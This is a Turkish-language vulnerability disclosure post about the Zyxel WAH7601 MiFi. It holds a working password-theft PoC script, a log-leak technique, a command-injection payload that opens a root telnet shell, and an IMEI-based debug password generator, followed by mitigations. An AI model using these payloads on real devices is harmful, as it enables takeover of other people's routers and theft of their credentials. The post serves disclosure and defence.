---
title: "Zyxel WAH7601: Parola İfşasından Root Shell'e Tam Saldırı Zinciri"
date: 2026-07-20 12:00:00 +0300
categories: [IoT, Güvenlik]
tags: [zyxel, wah7601, cve, cwe-522, cwe-78, command-injection, iot-security]
description: >-
  Zyxel WAH7601 4G MiFi üzerinde uçtan uca saldırı zinciri: kimlik doğrulamasız API ile
  yönetici parolasını kurtarma (CVE-2026-12984) ve gizli debug panelindeki log ifşası +
  komut enjeksiyonu ile root shell elde etme (CVE-2026-13206).
# author:            # _data/authors.yml içindeki kullanıcı adınızı yazın
# image: /assets/img/posts/zyxel-wah7601-tam-saldiri-zinciri/05-log-parola-ifsa.png
pin: false
---

## Giriş

Zyxel WAH7601, Türk Telekom tarafından satılan, Qualcomm MDM9x25 tabanlı bir 4G MiFi
cihazıdır. Bu yazıda, **yerel ağdan (LAN) başlayıp cihaz üzerinde `root` kabuğuna kadar**
uzanan saldırı zincirini adım adım anlatıyorum. Zincir iki ayrı zafiyeti birleştiriyor:

| CVE | CVSS 3.1 | CWE | Özet |
|---|---|---|---|
| [CVE-2026-12984](https://www.cve.org/CVERecord?id=CVE-2026-12984) | 8.2 | CWE-522 (Insufficiently Protected Credentials) | Yönetici parolası geri döndürülebilir özel bir kodlama ile saklanıyor ve **kimlik doğrulamasız** bir API'den okunabiliyor |
| [CVE-2026-13206](https://www.cve.org/CVERecord?id=CVE-2026-13206) | 9.8 | CWE-78 (OS Command Injection) + CWE-200 (Information Exposure) | Gizli debug paneli, gerçek parolayı sistem loglarına sızdırıyor ve AT CMD alanı üzerinden komut enjeksiyonuna izin veriyor |

Test edilen cihaz: **FW_TT_Zyxel_WAH7601_v2** (Türk Telekom markalı).

---

## Zafiyet 1 — CVE-2026-12984: Yetkisiz API ile Parola Kurtarma

Cihazın web arayüzü, yönetici parolasını düz metin ya da güvenli bir hash olarak değil;
**kolayca geri döndürülebilir, özel bir kodlama fonksiyonuyla** saklıyor. Arayüzün kaynak
kodundaki `encode_passwd` JavaScript fonksiyonu, her karakterin ASCII kodunu alıp rakam
rakam yeniden kodluyor:

```js
// js/newpasswd.js — encode_passwd (özet)
// "122" => "12" + charCode('2') => "1250"  (ASCII 122 = 'z')
var num = passtext.charCodeAt(i) + "";
if (num.length == 1)       encode_str += "00" + digital.charCodeAt(parseInt(num));
else if (num.length == 2)  encode_str += "0"  + num.substr(0,1) + digital.charCodeAt(parseInt(num.substr(1,1)));
else if (num.length == 3)  encode_str += num.substr(0,2) + digital.charCodeAt(parseInt(num.substr(2,1)));
```

Daha da kötüsü: bu kodlanmış parola, **hiçbir oturum/giriş gerektirmeden**
`data.ria?FileID=1&sect_name=DEVICE` uç noktasından okunabiliyor. Yani LAN'daki herhangi
bir istemci, yöneticinin belirlediği parolayı alıp çözebiliyor:

![Kodlanmış parolanın yetkisiz API yanıtı](/assets/img/posts/zyxel-wah7601-tam-saldiri-zinciri/01-kodlanmis-parola-api.png)
*`data.ria?FileID=1&sect_name=DEVICE` yanıtı — `web_passwd` alanındaki kodlanmış parola*

### PoC — Parola Çözücü

```python
import requests
import json

def decode_passwd(encoded_text):
    decoded_chars = []

    if not isinstance(encoded_text, str) or len(encoded_text) % 4 != 0:
        return "[ERROR] Invalid or corrupt password format."

    for i in range(0, len(encoded_text), 4):
        chunk = encoded_text[i:i+4]
        try:
            if not chunk.startswith('0'):
                ascii_part1 = chunk[:2]
                ascii_part2_char = chr(int(chunk[2:]))
                full_ascii_str = ascii_part1 + ascii_part2_char
                original_char = chr(int(full_ascii_str))
                decoded_chars.append(original_char)
            elif chunk.startswith('0') and not chunk.startswith('00'):
                ascii_part1 = chunk[1]
                ascii_part2_char = chr(int(chunk[2:]))
                full_ascii_str = ascii_part1 + ascii_part2_char
                original_char = chr(int(full_ascii_str))
                decoded_chars.append(original_char)
            elif chunk.startswith('00'):
                if chunk == '0000':
                    decoded_chars.append('?')
                else:
                    full_ascii_str = chr(int(chunk[2:]))
                    original_char = chr(int(full_ascii_str))
                    decoded_chars.append(original_char)
        except (ValueError, TypeError):
            decoded_chars.append('[?]')

    return "".join(decoded_chars)

def get_and_decode_password():
    url = "http://192.168.0.1/data.ria?FileID=1&sect_name=DEVICE"
    print(f"Sending request to '{url}'...")

    try:
        response = requests.get(url, timeout=5)
        response.raise_for_status()

        data = response.json()
        device_info = data.get("DEVICE")
        if device_info:
            encoded_password = device_info.get("web_passwd")
        else:
            encoded_password = None

        if encoded_password:
            print("\nSuccessfully received data!")
            print(f"Encoded Data from Device: {encoded_password}")

            decoded_password = decode_passwd(encoded_password)
            print(f"Decoded Password: {decoded_password}")
        else:
            print("\n[ERROR] Received JSON response, but the 'web_passwd' field was not found.")
            print("Received Data:", data)

    except requests.exceptions.Timeout:
        print(f"\n[ERROR] The request timed out. The device at ({url}) is not responding or there is a network issue.")
    except requests.exceptions.RequestException as e:
        print(f"\n[ERROR] An error occurred while connecting to the device: {e}")
    except json.JSONDecodeError:
        print("\n[ERROR] The response from the device is not in JSON format. Raw response:")
        print(response.text)
    except Exception as e:
        print(f"\n[ERROR] An unexpected error occurred: {e}")

if __name__ == "__main__":
    get_and_decode_password()
```

![PoC betiğinin çalışması](/assets/img/posts/zyxel-wah7601-tam-saldiri-zinciri/02-decode-poc.png)
*PoC çıktısı — API'den gelen kodlanmış veri çözülüyor*

![Çözülmüş parola](/assets/img/posts/zyxel-wah7601-tam-saldiri-zinciri/03-cozulmus-parola.png)
*Çözülen yönetici parolası (düz metin)*

Bu parolayla yönetici paneline tam yetkili giriş yapılabiliyor.

---

## Zafiyet 2 — CVE-2026-13206: Debug Paneli, Log İfşası ve Komut Enjeksiyonu

Yapılan dizin taraması (dirb/gobuster) sonucunda `http://192.168.0.1/debug_mode.html`
adresinde, normal kullanıcılardan **gizlenmiş bir web paneli** keşfedildi. Panel giriş
şifresi istiyor:

![Gizli debug paneli giriş ekranı](/assets/img/posts/zyxel-wah7601-tam-saldiri-zinciri/04-debug-login.png)
*Gizli debug paneli (`debug_mode.html`) giriş ekranı*

### Parolanın Loglara Sızması

Forma bilinçli olarak **yanlış bir şifre** girildiğinde, arka planda çalışan `debug_fcgi`
süreci tetikleniyor ve cihazın **beklediği gerçek parola**, modemin standart yönetim
panelindeki **"Monitör → Sistem Logları"** ekranına **açık metin olarak** düşüyor:

```text
Jun 18 14:05:39 mdm9625-perf user.info debug_fcgi: doLogin : final_pw 8ac8e ,
conf_passwd YanlışŞifre

Debug passwd = 8ac8e
```

![Log izleme ekranındaki parola ifşası](/assets/img/posts/zyxel-wah7601-tam-saldiri-zinciri/05-log-parola-ifsa.png)
*Hatalı giriş denemesi sonrasında "Monitör → Sistem Logları"nda açık metin parola (`final_pw 8ac8e`)*

Logdan elde edilen `8ac8e` parolasıyla debug paneline başarıyla giriş yapıldı.

### AT CMD Alanında Komut Enjeksiyonu → Root Shell

Debug panelindeki **AT Debug Server Settings → AT CMD** alanı, kullanıcı girdisini
filtrelemeden `system()` ile çalıştırıyor. `|` gibi kabuk operatörleri engellenmediği
için, arka planda bir telnet servisi başlatmak yeterli:

```bash
| telnetd -l /bin/sh -p 9999 &
```

![AT CMD alanına zararlı payload girilmesi](/assets/img/posts/zyxel-wah7601-tam-saldiri-zinciri/06-at-cmd-payload.png)
*AT CMD alanına `| telnetd -l /bin/sh -p 9999 &` payload'ının girilmesi*

```text
$ telnet 192.168.0.1 9999
Trying 192.168.0.1...
Connected to 192.168.0.1.
Escape character is '^]'.
OpenEmbedded Linux mdm9625-perf

/bmdefsys/usr/bin # id
uid=0(root) gid=0(root)
```

![Cihaza root olarak bağlanılması](/assets/img/posts/zyxel-wah7601-tam-saldiri-zinciri/07-root-shell-kanit.png)
*Payload sonrası başlatılan telnet servisine bağlanıp `uid=0(root)` shell elde edilmesi*

Cihaza **`root` yetkisiyle**, interaktif bir kabuk üzerinden tam erişim sağlandı.

---

## Saldırı Zinciri — Özet

1. LAN'daki saldırgan `data.ria?FileID=1&sect_name=DEVICE` ile kodlanmış yönetici
   parolasını çeker ve `encode_passwd`'ün tersiyle çözer (**CVE-2026-12984**).
2. (Alternatif/kısa yol) Gizli `debug_mode.html` paneline yanlış şifre gönderilir;
   cihaz gerçek debug parolasını sistem loglarına basar (**CVE-2026-13206**).
3. Debug paneline girilir; AT CMD alanına `| telnetd -l /bin/sh -p 9999 &` yazılır.
4. Saldırgan 9999 portuna bağlanır → `uid=0(root)` interaktif shell.

Zincirin en kritik halkası: **parola doğrulamasının kendisi bilgi sızdırıyor** — kimlik
doğrulama sürecini tetikleyebilen herkes, doğrulama sırrını da elde edebiliyor.

---

## Ek: Arka Planda Ne Oluyor? (Tersine Mühendislik Notları)

`debug_fcgi` ikilisi üzerinde yaptığım tersine mühendislik, log ifşasının tesadüf
olmadığını gösteriyor:

- Debug girişi (`doLogin`) cihazın **IMEI'sini** QMI DMS servisi üzerinden okuyor
  (`DMS_Client::dms_get_device_serial_numbers`).
- `token = IMEI[7:14]` alınıyor, `MD5(token)` hesaplanıyor ve hash'in
  **5., 10., 15., 20., 25. karakterleri** 5 haneli debug parolasını oluşturuyor:

```python
import hashlib
imei  = "123456789012345"          # örnek
token = imei[7:14]                 # "8901234"
md5   = hashlib.md5(token.encode()).hexdigest()
pw    = "".join(md5[i] for i in (4, 9, 14, 19, 24))   # "7b7f7"
```

- `doLogin`, **her giriş denemesinde** `final_pw` (doğru şifre) ve `conf_passwd`
  (girilen şifre) değerlerini `syslog`'a yazıyor — "Monitör → Sistem Logları"
  ifşasının kaynağı tam olarak bu.
- IMEI, normal yönetim arayüzünde (`sysinfo.asp`, `system_about.asp`,
  `lteModem.asp`) açıkça görüntülendiği için, yönetici girişi olan biri debug
  parolasını doğrudan hesaplayabilir.
- `debug_fcgi`'de tek enjeksiyon noktası AT CMD değil: diag server adresi,
  TR-069 yapılandırması ve debug login parametreleri de `system()`/`popen`'a
  temizlenmeden aktarılıyor.


---

## Etki

| Kriter | Değerlendirme |
|---|---|
| Ön koşul | LAN erişimi (ya da cihazın kablosuz ağına bağlı olmak) |
| Kimlik doğrulama | Gerekmiyor (API parolasız; debug şifresi loglardan okunuyor) |
| Sonuç | Yönetici paneline tam erişim + cihazda `root` shell (RCE) |
| Ek risk | Cihazın trafiği, SMS/AT kanalı, SIM ve diğer servisler üzerinde tam kontrol |

## Öneriler

1. **Debug bileşenleri kaldırılmalı:** Üretim firmware'lerinden `debug_mode.html`
   arayüzü ve `debug_fcgi` CGI mimarisi tamamen çıkarılmalı.
2. **Loglama düzeltilmeli:** Kimlik doğrulama sürecinde kullanılan gerçek parolalar
   ya da doğrulama özetleri hiçbir senaryoda (başarılı/başarısız) loglanmamalı.
3. **Girdi doğrulama:** Kabuğa iletilen tüm parametreler (özellikle AT CMD alanı)
   sıkı bir whitelist'ten geçirilmeli; `& ; | \`` gibi karakterler engellenmeli.
4. **Parola saklama:** `encode_passwd` gibi geri döndürülebilir kodlamalar yerine
   uygun KDF/hash (ör. Argon2/bcrypt) kullanılmalı ve hassas bilgiler
   kimlik doğrulamasız uç noktalardan kaldırılmalı.

## Referanslar

- [CVE-2026-12984 — Insufficiently Protected Credentials (CWE-522)](https://www.cve.org/CVERecord?id=CVE-2026-12984)
- [CVE-2026-13206 — OS Command Injection (CWE-78)](https://www.cve.org/CVERecord?id=CVE-2026-13206)
- [CWE-522: Insufficiently Protected Credentials](https://cwe.mitre.org/data/definitions/522.html)
- [CWE-78: Improper Neutralization of Special Elements used in an OS Command](https://cwe.mitre.org/data/definitions/78.html)

> **Yasal uyarı:** Bu yazı, kendi cihazım üzerinde yapılan güvenlik araştırmasına
> dayanır. Açıklanan tekniklerin yetkiniz olmayan sistemlerde kullanılması yasa
> dışıdır.
